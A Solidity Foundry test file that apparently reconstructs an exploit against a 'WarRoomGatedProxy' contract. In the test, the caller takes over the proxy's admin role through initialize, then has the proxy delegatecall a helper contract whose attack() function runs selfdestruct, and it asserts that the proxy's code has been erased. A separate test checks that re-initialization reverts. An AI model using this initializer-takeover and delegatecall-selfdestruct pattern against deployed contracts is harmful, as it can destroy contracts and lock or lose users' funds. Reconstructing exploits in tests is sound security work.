// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.6.12;

import "forge-std/Test.sol";
import "../lib/WarRoomGatedProxy.sol";

contract LocalSelfdestructReconstructionTest is Test {
    WarRoomGatedProxy target;
    address attackerContract;

    function setUp() public {
        target = new WarRoomGatedProxy();
        attackerContract = address(new DestructiveDelegateTarget());

        assertTrue(isContract(address(target)), "target has code before exploit");

        address[] memory approved = new address[](1);
        approved[0] = address(this);
        target.initialize(address(this), approved);

        assertTrue(target.hasRole(target.DEFAULT_ADMIN_ROLE(), address(this)), "attacker becomes admin");
        assertTrue(target.hasRole(target.APPROVED_ACCOUNT_ROLE(), address(this)), "attacker becomes approved");

        bool ok = target.call(
            attackerContract,
            0,
            abi.encodeWithSignature("attack()"),
            1
        );
        assertTrue(ok, "delegatecall succeeded");
    }

    function testTargetCodeRemovedAfterSetupTransaction() public {
        assertFalse(isContract(address(target)), "target code removed after delegatecall selfdestruct");
    }

    function isContract(address account) internal view returns (bool) {
        uint256 size;
        assembly { size := extcodesize(account) }
        return size > 0;
    }
}

contract LocalInitializerReconstructionTest is Test {
    function testSecondInitializeReverts() public {
        WarRoomGatedProxy target = new WarRoomGatedProxy();
        address[] memory approved = new address[](1);
        approved[0] = address(this);
        target.initialize(address(this), approved);

        vm.expectRevert("Initializable: contract is already initialized");
        target.initialize(address(this), approved);
    }
}

contract DestructiveDelegateTarget {
    function attack() external {
        selfdestruct(payable(msg.sender));
    }
}
